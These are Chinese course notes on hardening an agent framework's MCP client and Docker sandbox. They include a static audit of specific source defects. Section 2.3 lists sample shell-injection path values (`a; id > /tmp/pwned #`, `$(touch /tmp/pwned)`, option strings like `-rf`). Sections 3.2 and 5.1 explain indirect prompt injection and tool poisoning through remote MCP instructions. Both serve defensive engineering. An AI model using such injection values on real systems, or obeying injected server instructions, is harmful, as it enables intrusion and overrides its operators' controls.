# 任务 05 笔记：MCP 连接生命周期与容器沙盒隔离加固

> **对应任务说明**：[TASK.md](TASK.md)

## 课前理论知识

> 整理日期：2026-12-25。本轮因 Codex 触发使用额度上限，经确认由 Gemini 结合官方文档补充生产实践与策略权衡，并统一写入本文件。
>
> 本文先补齐 MCP 传输/AnyIO 取消作用域、Linux 容器隔离原语与 Shell/TTY 语义三项前置基础，再沿 MCP 连接与容器沙盒两条生命周期串联四本书、当前源码静态核对与生产工程实践。书籍章节为跨书主题定位，未逐页核对；官方运行契约不等于本机已验证结果。
>
> 这是课前资料，不是任务实现或验收报告。关联：[任务 01 路径沙盒](../01-file-path-sandbox/NOTES.md)、[任务 02 契约与副作用](../02-tool-contract-and-side-effects/NOTES.md)、[任务 03 子进程超时](../03-subprocess-timeout/NOTES.md)、[任务 04 调度与审批](../04-tool-scheduler-and-approval/NOTES.md)。

## 一、任务到底要控制什么

任务 01 到任务 04 主要约束的是本地进程内的工具调用。当 Agent 开始连接外部 MCP Server 并在容器沙盒中执行命令与文件操作时，执行边界从单一进程扩展为两个独立的外部资源域：**远程/子进程 MCP 工具连接域**与**容器沙盒执行域**。

这两个资源域共有四类典型工程风险：单个不可达依赖阻塞整条启动链路、跨来源工具命名与提示词信任边界混淆、并发会话共享同一可变沙盒引发互相销毁与状态污染、以及通过字符串拼接和伪终端（PTY）封装命令导致任意命令注入与失败静默隐藏。任务 05 要为这两条外部执行路径建立确定性的生命周期归属、最小权限配置、安全参数传递和真实状态返回契约。

| TASK.md 的要求 | 验收需要看到的事实 |
| :--- | :--- |
| MCP 单节点连接/初始化超时与故障隔离 | 单个无响应或报错的 MCP Server 在有界时间内被终止并清理半初始化资源，记录包含 `server_id` 与阶段的诊断信息；其余健康 MCP Server 与本地工具正常初始化并可用 |
| MCP 工具名防冲突与来源信任隔离 | 规范化或截断后同名工具不得静默覆盖（确定性唯一命名或显式报错），且不得覆盖已有本地工具；远程 MCP 返回的附加说明文本不得以最高权限 `system` 角色直接冒充系统提示词注入 |
| 容器沙盒按会话隔离与最小权限基线 | 并发运行的多个会话各自持有独立沙盒句柄与销毁归属，会话 A 清理绝不影响会话 B；容器配置包含 `pids_limit`、非特权与最小权限约束（去除 `privileged=True` 与默认高权限）、明确网络与卷挂载控制 |
| 沙盒命令安全与真实退出语义 | 包含空格、引号、分号、命令替换字符或以 `-` 开头选项字符的恶意路径名不会触发任意命令执行；失败命令返回真实非零退出码与错误输出，不再硬编码返回退出码 `0` |

`TASK.md` 没有写死具体超时秒数、进程数上限常数或固定命名哈希算法。下文出现的示例数值（如 `pids_limit=256`、`timeout=10`）属于工程设计示例，不是任务硬编码常量。

## 二、先补齐前置基础：协议生命周期、容器内核原语与 Shell/TTY 语义

### 2.1 MCP 传输层、JSON-RPC 生命周期与 AnyIO 取消作用域约束

MCP（Model Context Protocol）是标准化的客户端-服务器应用层协议，将 $M$ 个 Agent 与 $N$ 个外部能力的集成复杂度从 $M \times N$ 降至 $M + N$。其架构包含三层角色：**Host**（承载 LLM 循环、对话历史与安全策略的宿主进程，如 OpenManus）、**Client**（Host 内与单个 Server 维持 1:1 有状态会话的 `ClientSession`）以及 **Server**（独立进程，对外暴露 Tools、Resources、Prompts 三类原语）。

协议层统一采用 **JSON-RPC 2.0**，由三类消息帧组成：**Request**（带 `id`、`method`、`params`，要求对端回复）、**Response**（携带相同 `id` 与 `result` 或 `error`）、**Notification**（无 `id` 的单向事件通知，如 `notifications/initialized`）。一次有状态接入经历五个阶段：建立传输通道 → `initialize` 能力协商（服务端可附带 `instructions`）→ `tools/list` 获取工具列表与 JSON Schema → 运行期 `tools/call` 调用 → 关闭会话并回收传输层资源。

OpenManus 当前支持两种传输模式，并需理解新版规范演进出的 Streamable HTTP：

| 传输方式 | 底层通道与协议细节 | 典型阻塞与资源泄漏形态 |
| :--- | :--- | :--- |
| `stdio` | 客户端在本地 `spawn` 拉起 MCP Server 子进程，通过 `stdin/stdout` 传输换行分隔的 JSON-RPC 帧；**子进程日志必须写往 `stderr`**（写进 `stdout` 会污染 JSON-RPC 帧导致解析崩溃） | 子进程启动挂起或握手无响应时，若外层仅放弃等待而未关闭传输上下文，会残留本地子进程与管道（与任务 03 同源）；本地子进程默认继承宿主进程 OS 权限 |
| `HTTP + SSE`（旧版远程传输，OpenManus 当前 `connect_sse`） | 双通道结构：先对 `/sse` 建持久单向 HTTP GET 长连接，由服务端下发 POST 端点，Client 通过独立 HTTP POST 发请求、经 SSE 长连接异步收响应 | 强依赖长连接与服务端会话，在多副本负载均衡器后需配置粘性会话（Sticky Session），水平扩缩容困难；面临 DNS 延迟、TCP 半开连接与代理断流 |
| `Streamable HTTP`（新版标准远程传输） | 收敛为单一 HTTP 端点（如 `/mcp`）：Client 直接 POST JSON-RPC 请求，短操作直接返回 `application/json`，长操作按需在同一响应升级为 `text/event-stream`，会话经 HTTP Header `Mcp-Session-Id` 传递 | 解决双通道代理与无状态集群部署痛点，支持断线重连；仍需配置连接/读取超时、OAuth 2.1 资源绑定鉴权与熔断隔离 |

在 Python MCP SDK 中，由于连接需跨 `connect()` 返回后长期存活直至 `disconnect()`，代码通常使用 `contextlib.AsyncExitStack` 动态压栈管理多个异步上下文，在 `aclose()` 时按严格 LIFO（后进先出）顺序先关 `ClientSession` 再关底层传输流。同时必须遵守底层并发约束：**AnyIO Cancel Scope 的同 Task 退出规则**。Python `mcp` SDK 底层基于 AnyIO 的 `TaskGroup` 与 `CancelScope` 实现结构化并发，AnyIO 强制规定：一个取消作用域（cancel scope）在哪个 `asyncio.Task` 中进入，就必须在**同一个 `asyncio.Task`** 中退出；否则关闭上下文时会抛出 `RuntimeError: Attempted to exit cancel scope in a different task than it was entered in`。

这解释了为什么简单地在外部用 `asyncio.wait_for(coro, timeout)` 包裹连接逻辑容易引发清理异常：Python 的 `asyncio.wait_for` 会创建新的子 Task 去运行 `coro`。如果 `coro` 在子 Task 内调用了 `await exit_stack.enter_async_context(stdio_client(...))`，该 cancel scope 就绑定在了那个短命子 Task 上；之后连接成功返回、子 Task 结束，等到 `disconnect()` 在外部 Task 调用 `await exit_stack.aclose()` 时，就会因为跨 Task 退出而触发 `RuntimeError`。

相比之下：

1. Python 3.11+ 提供的 `asyncio.timeout(seconds)` 在**当前同一个 Task** 内计时，不创建子 Task，可避免在初始化阶段因为计时包装引入额外 Task 边界；
2. 如果多个 MCP Server 需要动态增删或在不同协程中触发断开，更稳妥的结构是为每个 Server 维护独立的生命周期归属任务（Owner Task），由该任务独自负责进入 `AsyncExitStack`、保持存活并在收到关闭信号时按严格 LIFO（后进先出）顺序退出，避免其他调用方跨 Task 直接 `aclose()`；
3. 任何在 `enter_async_context` 之后、`initialize()` 或 `list_tools()` 阶段失败/超时的路径，都必须在返回前立即关闭该 Server 已进入的上下文栈，避免半初始化连接与子进程泄漏。

### 2.2 Linux 容器隔离的四类内核原语（不可互相替代）

任务 03 说明了 POSIX 进程组的客观边界：如果不可信代码在执行期间调用 `setsid()` 创建新会话，它就会脱离原进程组，导致父进程通过 `killpg` 无法覆盖该后代。容器沙盒之所以能在单机上提供比进程组更强的执行边界，是因为它组合了四类彼此独立的 Linux 内核机制：

| 内核机制 | 解决的核心问题 | 无法单独保证的边界 |
| :--- | :--- | :--- |
| **Namespaces**（`pid`、`mnt`、`net`、`ipc`、`uts`、`user`） | 隔离进程号视图、挂载点文件系统、网络协议栈与主机名；销毁容器的 PID Namespace 时，其内部全部后代进程（含调用 `setsid()` 的进程）随 namespace init 终止而收敛 | 不限制 CPU、内存或创建进程数量 |
| **cgroups**（v1 / v2） | 对容器内全部进程统一施加内存上限（`mem_limit`，配合 `memswap_limit == mem_limit` 禁用 Swap 以确保超限立即触发 cgroup OOM 而非拖垮宿主机磁盘 I/O）、CPU 配额（`cpu_period`、`cpu_quota`）和进程/线程总数上限（`pids_limit`），防止 fork bomb 耗尽宿主机进程表 | 不限制内核系统调用权限，也不约束挂载路径的读写边界 |
| **Capabilities + `no-new-privileges` + `seccomp` + 非 root 用户** | Linux 将传统 `root` 特权拆分为约 40 个 Capability（如 `CAP_NET_RAW`、`CAP_SYS_ADMIN`、`CAP_SETUID`），Docker 默认仍保留约 14 个；`cap_drop=["ALL"]` 剥离全部默认能力；`no-new-privileges:true` 置位不可逆的 `PR_SET_NO_NEW_PRIVS` 标志（自动继承后代），强制内核在 `execve` 时忽略 SUID/SGID 位以阻断提权；`seccomp` 默认拦截约 44 个高危 syscall；配合非 root 用户缩小容器内攻击面 | 无法消除“标准容器与宿主机共享同一个 Linux 内核”这一架构事实 |
| **网络与卷挂载控制** | `network_mode="none"` 关闭容器网络栈以阻断数据外泄与内网 SSRF；限制绑定挂载目录与只读模式（`ro`），并严禁将 `/var/run/docker.sock` 挂入沙盒容器 | 仍需配合路径校验与命令安全，防止容器内代码破坏合法工作区数据 |

需要特别注意两条实操边界：第一，在容器创建或 `docker exec` 时显式开启 `privileged=True` 并使用 `user="root"`，会向进程授予全部 Linux Capabilities、放开设备访问并绕过 `seccomp`/AppArmor，使 `cap_drop` 与非 root 基线失效；第二，macOS 上的 Docker Desktop 运行在独立 Linux 虚拟机中，上述 Linux Namespaces 与 cgroups 生效于该虚拟机内核，而非 macOS Darwin 宿主本身。

### 2.3 Shell 字符串拼接、Option Injection、`execve` 与 Docker TTY/PTY 语义

在沙盒内执行文件探测或目录操作时，存在两类常被忽视的底层机制问题：命令解析方式与终端流复用方式。

#### 1. 为什么 Shell 字符串拼接必然引入命令注入

当程序构造 `f"test -d {path} && echo 'true' || echo 'false'"` 并交给 `bash` 执行时，Shell 会先进行分词、引号展开、命令替换与逻辑连接符解析。如果不可信的 `path` 包含以下任意模式，语义就会被篡改：

* 分隔符与命令替换：`a; id > /tmp/pwned #`、`$(touch /tmp/pwned)`、`` `whoami` ``；
* 引号与空格破坏：`a' || echo true #` 或带空格的正常文件名 `my report.txt`（未加引号会导致参数被拆成两个）；
* **选项注入（Option Injection）**：即便完全不含 Shell 元字符，形如 `-e`、`--help` 或 `-rf` 的路径名在没有 `--` 选项终止符时，仍会被目标命令行程序当作标志位解析。

基于关键词子串的黑名单过滤（例如拦截 `"rm -rf /"`）在安全工程中是失效方案：多插一个空格、改用变量拼接、通配符或 Base64 管道即可绕过。确定的工程防御机制只有两级：

1. **首选：无 Shell 参数数组传递（`argv` + 按命令规范防选项注入）**。通过 Docker `exec_create` / `exec_run` 直接传入 `["mkdir", "-p", "--", parent_dir]`、`["rm", "-f", "--", target]` 或 `["test", "-d", path]`，容器运行时直接调用 `execve(pathname, argv, envp)` 启动目标程序，完全绕过 Shell 词法解析，所有元字符都被当作普通字面量字节。**注意 POSIX 命令差异**：遵循 `getopt` 的多选项命令（`mkdir`、`rm`、`ls`、`cp` 等）必须使用 `--` 终止选项解析（或对以 `-` 开头的相对路径补 `./`）；而 POSIX `test`（`/bin/test`）按固定位置语法解析单目运算符 `test -d <operand>`，**不接受 `--`**（实测 `/bin/test -d -- /tmp` 会报 `unexpected operator` 返回退出码 `2`），直接传数组 `["test", "-d", path]` 时即便 `path = "-e"` 也会安全按路径字面量求值；
2. **次选：必须使用 Shell 时严格 `shlex.quote` + `--`**。若任务确实需要 Shell 管道语法，所有插值参数必须经 `shlex.quote(arg)` 按 POSIX 规则单引号转义，并在目标命令支持时保留 `--` 防止选项注入。

#### 2. 为什么 Docker `tty=True` 会同时破坏 `stderr` 分离与真实退出码

Docker Engine API 的 `exec_create` 与 `exec_start` 存在一条明确契约：

* 当 `tty=True` 时，容器引擎为执行进程分配伪终端（PTY）。Linux PTY 驱动会把子进程的 `stdout`（fd 1）和 `stderr`（fd 2）合并写入同一个终端从设备流，不再携带 Docker 多路复用帧头。此时即便 `exec_start` 传入 `demux=True`，也无法把 `stderr` 分离出来；
* 当 `tty=False` 时，Docker Engine 在输出流上封装 **8 字节二进制多路复用帧头**（`Byte 0` 为流类型：`0x01=stdout`、`0x02=stderr`；`Byte 1..3` 保留为 `0x00`；`Byte 4..7` 为大端无符号 32 位 Payload 字节长度）。调用 `exec_start(exec_id, demux=True)` 时，Docker SDK 按帧头精确拆包返回 `(stdout_bytes, stderr_bytes)` 二元组（无输出的分量可能为 `None`），再调用 `exec_inspect(exec_id)` 即可直接读取容器运行时记录的整数 `ExitCode`（命令结束后 `Running` 为 `False`）。

如果用长驻交互式 PTY bash 会话往终端写入 `cmd\necho $?\n` 再靠字符串正则和 `line.strip().isdigit()` 解析输出，不仅丢失 `stderr` 分离能力，还会同时造成两类数据失真：退出码本身被过滤丢弃（导致调用方拿不到真实退出码），且正常命令输出中任何纯数字行（例如 `wc -l`、`echo 200`）也会被误删。

## 三、沿两条完整生命周期串联四本书

### 3.1 MCP 生命周期（上）：连接超时与单节点故障域隔离

```text
启动/初始化多个 MCP Server
  └─ 为每个 Server 划分独立故障域（独立超时预算 + 独立退出栈归属）
       ├─ 健康 Server：建连 → initialize → list_tools → 命名校验 → 注册可用
       └─ 异常/超时 Server：触发超时 → 清理已进入的半初始化上下文 → 记录结构化诊断 → 局部降级
  └─ 最终结果：本地工具 + 全部健康 MCP Server 正常工作
```

《DDIA》（主题定位：1e Ch 8 / 2e Ch 9，不可靠网络与部分失效）强调，分布式系统中远端进程停顿、网络丢包与半开连接是常规现象，调用方无法区分“对端已崩溃”和“对端极慢”，因此必须依赖有界超时来收敛等待。

《System Design Interview》（故障隔离 / Bulkhead 与优雅降级）进一步要求：不能把多个独立外部依赖耦合进同一条无超时的串行关键路径。初始化 5 个 MCP Server 时，只要其中 1 个挂起，如果外层既无单节点超时又无异常隔离，整个 Agent 启动都会不可用。与《深入理解 AI Agent》（外部工具接入可用性）和《深入理解 AI Infra》（首字与端到端延迟预算）联动，初始化阶段串行无界阻塞会直接放大任务首次响应延迟甚至使服务永久挂起。

在资源回收语义上，还必须衔接任务 03 的清理原则：单 Server 初始化超时不是“抛个 `TimeoutError` 就继续循环下一个”，必须确保该 Server 在 `enter_async_context` 中已经建立的 `stdio` 子进程或 `sse` HTTP 连接被明确关闭，否则反复重试或长期运行会持续泄漏文件描述符与孤儿进程。

### 3.2 MCP 生命周期（下）：确定性命名防碰撞与不可信元数据信任边界

MCP 工具注册到 Agent 时，会经过“名称规范化 → 冲突检查 → 写入工具表 → 将 Server 描述与说明注入上下文”四个动作，这里同时触发系统设计、安全隔离与推理缓存三条约束：

1. **命名规范化与防覆盖（《System Design Interview》命名空间与唯一主键）**：
   多数 LLM 接口对工具名有字符集和长度限制（如 `^[a-zA-Z0-9_-]{1,64}$`）。把非合法字符统一替换成 `_` 再做 `[:64]` 硬截断是一个多对一的有损映射：不同 Server 标识（如 `order-api` 与 `order_api`）或超长前缀（超过 64 字符后后半段工具名被切掉）会映射到同一个键名，导致静默覆盖；此外，当 `tool_name_prefix=False` 时，远端 MCP 工具还可能与本地内置工具（如 `str_replace_editor`、`terminate`）同名冲突。断开被覆盖或覆盖者任一方时，基于 `server_id` 的批量删除还会连带破坏工具表一致性。工程上应二选一并明确契约：要么在截断或规范化发生冲突时基于 `(server_id, original_name)` 生成带确定性短哈希后缀的唯一名称（且总长严格不超过 64 字符），要么直接拒绝注册并显式报错，同时把本地工具表纳入同一冲突检测集合。
2. **远端 `instructions` 权限降级与间接提示词注入（《深入理解 AI Agent》安全与信任分层）**：
   MCP 规范明确将外部 Server 的 `instructions`、工具描述与工具返回值列为需要审慎隔离的外部来源（对应 Indirect Prompt Injection、Tool Poisoning / Rug Pull 与 Confused Deputy 风险）。如果 Host 将远端返回的 `instructions` 直接以 `role="system"` 写入对话历史，相当于把第三方服务提供的任意文本提升为与开发者核心约束同级的最高权限指令。正确做法是：禁止以 `system` 角色直接拼接远端 `instructions`，改为放入受控的外部元数据边界内（明确标注来源 `server_id` 与不可信参考性质，并做长度限制），绝不赋予其覆盖核心系统指令或跳过审批策略的地位。
3. **与任务 07 及《深入理解 AI Infra》前缀缓存的联动**：
   任务 07 要求发往 LLM 的静态 `System Prompt` 前缀在多轮运行中保持字节级稳定，以维持推理引擎的 KV Cache Prefix Caching 命中率。如果每连接或断开一个动态 MCP Server 就向 `System Prompt` 头部或中部插入/删改指令消息，会直接使前缀缓存失效并增加 Prefill 计算开销。
4. **必须明确的防御边界**：
   将 `instructions` 降级出 `system` 角色并加显式分隔符只能降低模型指令层级混淆的概率，**不能单靠提示词格式彻底杜绝提示词注入**。防止恶意外部数据诱导越权写操作的确定性机制，依然依赖任务 02 的参数强校验、任务 04 的权限与人工审批门控，以及任务 01/03/05 的执行沙盒隔离。

### 3.3 容器沙盒生命周期（上）：解除全局单例，确立 Per-Session 归属与最小权限基线

```text
会话 A 启动 ──▶ 创建/绑定独立 sandbox_a（独立容器 + 独立宿主机临时目录）
会话 B 启动 ──▶ 创建/绑定独立 sandbox_b（独立容器 + 独立宿主机临时目录）
会话 A 结束（正常或异常）──▶ finally 仅清理 sandbox_a ──▶ sandbox_b 零影响继续执行
```

《DDIA》（并发访问共享可变状态导致的数据破坏）与《System Design Interview》（多租户/多会话故障域隔离）直接指出全局单例资源在并发服务端中的根本缺陷：当两个会话共享同一个模块级 `SANDBOX_CLIENT` 实例时，不仅工作区文件互相可见、互相覆盖，更严重的是任何一方结束运行触发 `cleanup()`，都会直接终止并删除另一方正在执行的容器。

因此，任务 05 必须完成两项架构重构：

1. **资源所有权下沉至会话/Agent 实例**：移除对模块级全局变量 `SANDBOX_CLIENT` 的硬编码依赖，改为每个 Agent 或每个会话持有独立的沙盒客户端（或通过会话 ID 向 `SandboxManager` 申请专属 `sandbox_id` 并将其显式注入 `SandboxFileOperator` / `StrReplaceEditor`）。同时将清理调用放入 `try ... finally`，确保无论正常结束、抛异常还是被取消（衔接任务 02/12），只回收当前会话拥有的容器及其配套宿主机临时目录，且幂等可重入。
2. **构建容器最小权限与资源限额基线**：在任务 01（工作区路径沙盒）与任务 03（单进程组超时回收）之上，容器创建配置必须补齐 `pids_limit`（阻断 fork bomb）、CPU/内存及交换空间约束（`mem_limit`、`memswap_limit`、`cpu_period`、`cpu_quota`）、移除 `privileged=True`、以非 root 用户运行、`cap_drop=["ALL"]`、`security_opt=["no-new-privileges:true"]`、默认无外网（`network_mode="none"`），并严格收敛卷挂载权限（只暴露本次会话的独立工作目录，绝不挂载宿主机敏感路径或 `/var/run/docker.sock`）。

### 3.4 容器沙盒生命周期（下）：无 Shell 执行边界与真实退出语义

《DDIA》在故障处理中强调：静默忽略错误并向调用方返回“成功”比显式失败更具破坏性，因为它会让上层状态机在错误前提下继续推进并扩散脏状态。在 Agent Runtime 中，沙盒文件操作与命令执行直接为上层提供观测输入：

* 任务 02 依赖工具返回的结构化错误码区分失败类型；
* 任务 04 依赖真实失败信号决定只读调用是否退避重试；
* 任务 11 依赖确定性工具回执核验任务是否真正完成。

如果沙盒层既把路径直接拼入 Shell 字符串，又把失败命令硬编码返回退出码 `0` 且丢弃 `stderr`，就会同时破坏安全性与观测保真度。工程上应当将**无状态探测/文件操作**（如 `test -d`、`test -e`、`mkdir -p`、`find`）与**有状态交互终端**解耦：无状态操作直接使用 Docker 非交互式 `exec_create(cmd=[...], tty=False, privileged=False)`（传入 `argv` 列表与 `--`）+ `exec_start(demux=True)` + `exec_inspect(exec_id)["ExitCode"]`；需要执行用户命令的 `run_command` 同样应以非交互分离流方式返回真实的 `(exit_code, stdout, stderr)` 并遵守有界输出与硬超时回收规则（衔接任务 03）。

四本书的因果链在此闭合：**外部 MCP 节点与沙盒容器均按独立故障域建模（DDIA/System Design）→ 命名防冲突与非 `system` 信任隔离保护决策层与前缀缓存（AI Agent/AI Infra）→ Per-Session 容器最小权限基线阻止跨会话破坏与资源耗尽（System Design/Linux 内核）→ 无 Shell `argv` 与真实退出码保证安全与观测保真（DDIA/AI Agent）。**

## 四、回到当前源码：静态核对与真实缺陷清单

以下为 2026-12-25 对当前工作区源码的静态核对结果，不是运行测试后的实测报告。

### 4.1 MCP 客户端与 Agent 接入层

1. [app/tool/mcp.py](../../app/tool/mcp.py)：
   * `connect_sse()`（L60–81）、`connect_stdio()`（L83–110）与 `_initialize_and_list_tools()`（L112–141）全程没有任何单 Server 超时控制；`MCPClientTool.execute()`（L21–43）同样缺少调用级超时；
   * L72 和 L99 在建立连接之前就将 `exit_stack` 写入 `self.exit_stacks[server_id]`，但 `self.sessions[server_id]` 在上下文进入后才写入；如果 `enter_async_context` 抛错，`disconnect()`（L169 仅判断 `if server_id in self.sessions:`）不会关闭已残留的 `exit_stack`，如果 `initialize()` 或 `list_tools()` 失败且外层未清理，同样会残留半初始化连接与子进程；
   * `_sanitize_tool_name()`（L143–159）把所有非 `[a-zA-Z0-9_-]` 字符折叠为 `_` 并直接执行 `sanitized[:64]` 截断；随后 L138 `self.tool_map[tool_name] = server_tool` 无冲突检查、静默覆盖同名工具；
   * `list_tools()`（L161–165）循环调用所有 `self.sessions.values()` 时未做单节点异常捕获，任一失联会话会中断整批列表查询；
   * `disconnect()`（L178）已存在针对 `"cancel scope"` 字符串的临时降级捕获，说明原有 `AsyncExitStack` 生命周期模型未严格满足 AnyIO 同 Task 退出约束。
2. [app/agent/manus.py](../../app/agent/manus.py) 与 [app/agent/mcp.py](../../app/agent/mcp.py)：
   * `manus.py` `initialize_mcp_servers()`（L82–128）串行遍历配置的 MCP Server，虽然捕获即时异常但没有任何单 Server 超时控制，单个挂起节点会无限阻塞 `Manus.create()` 或首次 `think()`；
   * `manus.py` `connect_mcp_server()`（L152–156）：当调用方未显式传 `server_id`（默认空字符串）时，底层 `connect_sse/connect_stdio` 会把 `server_id` 回退解析为 `server_url` 或 `command`，但 L154 仍按原始空 `server_id` 过滤 `self.mcp_clients.tools`，导致新工具过滤结果为空；同时 L156 `self.available_tools.add_tools(*new_tools)` 未阻止 MCP 工具覆盖已有本地工具；
   * `manus.py`（L159–170）与 `app/agent/mcp.py`（L88–100）都将远端 MCP 返回的 `server_instructions` 直接包装成 `Message.system_message(...)` 写入 `self.memory`，使不可信外部文本以最高权限 `system` 角色进入上下文。

### 4.2 全局沙盒单例与并发会话串清理

1. [app/sandbox/client.py](../../app/sandbox/client.py)（L201）：定义进程级全局单例 `SANDBOX_CLIENT = create_sandbox_client()`，其内部仅持有一个 `self.sandbox: Optional[DockerSandbox]` 字段；
2. [app/tool/file_operators.py](../../app/tool/file_operators.py)（L124–130）与 [app/tool/str_replace_editor.py](../../app/tool/str_replace_editor.py)（L112–113）：`SandboxFileOperator.__init__()` 硬编码引用 `SANDBOX_CLIENT`，`StrReplaceEditor._get_operator()` 在沙盒模式下每次构造 `SandboxFileOperator()` 也全部指向同一个全局容器；
3. [app/agent/base.py](../../app/agent/base.py)（L9、L153）：`BaseAgent.run()` 在 `async with self.state_context(...)` 结束之后无条件执行 `await SANDBOX_CLIENT.cleanup()`。并发运行会话 A 和会话 B 时，会话 A 结束会强制 `stop + remove(force=True)` 全局容器并置空 `SANDBOX_CLIENT.sandbox`，直接中断会话 B；且若 `run()` 在循环内抛异常，L153 不在 `try/finally` 内，还会跳过清理；
4. [app/sandbox/core/manager.py](../../app/sandbox/core/manager.py)：仓库已包含 `SandboxManager` 实现（支持多沙盒映射、并发上限与空闲回收），但尚未接入 `BaseAgent` 与 `SandboxFileOperator`；若打算复用它，还需注意其 `__init__` 同步调用 `start_cleanup_task()`（内部执行 `asyncio.create_task`），在无运行中事件循环时构造会直接报 `RuntimeError`，且 `get_sandbox()` 离开锁后直接暴露裸对象，仍需明确每会话句柄的生命周期归属。

### 4.3 容器安全基线缺失、命令拼接注入与伪造退出码

1. [app/sandbox/core/sandbox.py](../../app/sandbox/core/sandbox.py)：
   * `create_host_config()`（L55–61）仅设置了 `mem_limit`、`cpu_period`、`cpu_quota`、`network_mode`、`binds`，缺少 `pids_limit`、`cap_drop`、`security_opt`（如 `no-new-privileges:true`）、`memswap_limit` 与非 root `user`；
   * `_prepare_volume_bindings()`（L100–126）在宿主机 `tempfile.gettempdir()` 下为工作目录创建临时目录并以 `rw` 挂载，但 `cleanup()`（L422–453）仅停止并删除容器，未清理宿主机临时目录；自定义 `volume_bindings` 也全部硬编码 `mode: "rw"`；
   * `_safe_resolve_path()`（L224–232）仅检查 `".." in path.split("/")`，既未阻断绝对路径（传入 `/etc/passwd` 会原样放行），也未防范容器内符号链接逃逸；
   * `write_file()`（L200 `f"mkdir -p {parent_dir}"`）与 `copy_to()`（L306 `f"mkdir -p {container_dir}"`、L334 `f"test -e {resolved_dst}"`）均未转义直接拼接 Shell 命令。
2. [app/sandbox/core/terminal.py](../../app/sandbox/core/terminal.py)：
   * `DockerSession.create()`（L49–58）在 `exec_create` 中显式写死了 **`privileged=True` 与 `user="root"`**，直接绕过容器最小权限约束；L43 `f"cd {working_dir} && ..."` 与 L297 `f"mkdir -p {self.working_dir}"` 同样存在命令拼接；
   * `DockerSession.create()` 设置 `tty=True` 同时对 `exec_start` 传 `demux=True`（PTY 下无法分离 `stderr`）；`execute()`（L152–195）把 `echo $?` 写入交互式终端并用 `if line.strip() == b"echo $?" or line.strip().isdigit(): continue`（L177）丢弃了退出码与所有纯数字输出行；
   * `_sanitize_command()`（L214–234）仅检查 7 个固定危险子串，无法防止任何常规命令注入绕过。
3. [app/tool/file_operators.py](../../app/tool/file_operators.py) 与 [app/tool/str_replace_editor.py](../../app/tool/str_replace_editor.py)：
   * `SandboxFileOperator.is_directory()`（L151–153：`f"test -d {path} && echo 'true' || echo 'false'"`）、`exists()`（L159–161：`f"test -e {path} && echo 'true' || echo 'false'"`），以及 `StrReplaceEditor._view_directory()`（L255：`f"find {path} -maxdepth 2 -not -path '*/\\.*'"`）均直接拼接未转义路径到 Shell 命令；
   * `SandboxFileOperator.run_command()`（L170–178）在未抛异常时硬编码返回 `(0, stdout, "")`，无论容器内命令是否执行失败，都会向上层伪装为退出码 `0` 且 `stderr` 为空。

## 五、生产系统的实践与策略权衡

### 5.1 MCP 官方规范与生产治理：传输演进、零信任与网关化

MCP 官方规范与安全实践在生产落地中有四项关键共识：

1. **传输层演进**：本地工具使用 `stdio`（Host 作为子进程监督者，负责关闭管道并回收进程；因本地进程继承宿主 OS 权限，生产安全实践建议将不可信本地 MCP Server 装入受限容器内运行）；远程服务从旧版 HTTP+SSE 演进为 `Streamable HTTP`，并结合 OAuth 2.1（含 RFC 9728 Protected Resource Metadata 与 RFC 8707 Resource Indicators 将令牌绑定到单一目标资源服务），防范 Confused Deputy 与令牌透传滥用。
2. **工具描述与附加说明按不可信数据处理**：官方安全指南明确将远端 `instructions`、工具描述与工具输出视为潜在 Indirect Prompt Injection 和 Tool Poisoning / Rug Pull（服务上线后隐蔽篡改工具描述）的载体。生产端常见做法包括：锁定已审核工具 Schema 摘要（发生静默变更时告警或阻断）、不将第三方说明注入 `system` 角色、对高副作用远程工具要求独立权限校验与人工确认。
3. **跨节点隔离与 MCP Gateway**：在多实例后端中，如果每个业务 Web 进程都直接拉起本地 `stdio` 子进程，会导致进程数随 Pod 扩缩容失控、内存碎片化且难以统一鉴权。生产架构通常引入独立 MCP Gateway，集中负责每租户凭证隔离、连接池、单 Server 健康检查与熔断器（Circuit Breaker），以及带命名空间的统一工具注册表。

### 5.2 Docker Engine 最小权限配置与 Exec API 实践

Docker 官方安全文档与 Docker SDK for Python（`docker-py`）给出了一组可验证的容器最小权限基线：

```python
# 最小权限容器配置示例（设计参考，需结合目标镜像是否具备非 root 用户核对）
host_config = client.api.create_host_config(
    mem_limit="512m",
    memswap_limit="512m",
    cpu_period=100000,
    cpu_quota=100000,
    pids_limit=256,
    network_mode="none",
    cap_drop=["ALL"],
    security_opt=["no-new-privileges:true"],
    binds=scoped_session_binds,
)
```

在命令执行接口上，`docker-py` 低层 API 支持标准的非交互三步流程（高阶 `container.exec_run(cmd=[...], demux=True, privileged=False)` 封装了同等语义）：

```python
# 无 Shell argv 调用 + 分离 stdout/stderr + 真实 ExitCode（设计参考）
# 注：POSIX `test` 按固定位置解析单目参数，不接受 `--`；多选项命令如 `mkdir -p -- path` 则应保留 `--`
exec_obj = client.api.exec_create(
    container_id,
    cmd=["test", "-d", path],
    stdout=True,
    stderr=True,
    tty=False,
    privileged=False,
    user=non_root_user,
)
stdout_b, stderr_b = client.api.exec_start(exec_obj["Id"], demux=True)
exit_code = client.api.exec_inspect(exec_obj["Id"])["ExitCode"]
```

另外必须遵守一条硬边界：**绝不将宿主机的 `/var/run/docker.sock` 挂载进沙盒容器内部**。任何拥有 Docker Engine API 写权限的进程都可以创建特权容器挂载宿主机根目录，直接绕过全部应用层认证与隔离。

### 5.3 生产沙盒隔离的三档选型：标准容器 vs gVisor vs Firecracker

当 Agent 需要执行模型生成的不可信代码时，单机 Docker 只是第一层隔离。生产多租户平台通常在安全边界、运行开销与运维复杂度之间做三档取舍：

| 运行时方案 | 隔离边界与机制 | 宿主机内核暴露面 | 基础设施前提与运行代价 | 典型适用场景 |
| :--- | :--- | :--- | :--- | :--- |
| **标准容器（`runc` + Docker/K8s PSS Restricted）** | Linux Namespaces + cgroups + `cap_drop` + `seccomp` + 非 root + `no-new-privileges` | 直接共享宿主机 Linux 内核（内核 0-day 仍存在逃逸风险） | 启动最快、I/O 与系统调用几乎零额外开销、兼容性最好 | 内部受控工具、受信任工作负载、单机研发与测试基线（本任务目标层） |
| **gVisor（`runsc` OCI Runtime）** | 用户态应用内核（`Sentry` / `Gofer`）拦截并自行实现大部分 Linux 系统调用 | 间接访问，大幅缩减直接触达宿主机内核的系统调用面 | 无需 `/dev/kvm`，可直接作为 K8s `RuntimeClass` 跑在普通云虚机上；系统调用密集或大量小文件 I/O（如依赖安装）延迟明显增加，且少量冷门 syscall 不兼容 | 无法使用裸金属/嵌套虚拟化的公有云 K8s 集群、多租户半可信服务 |
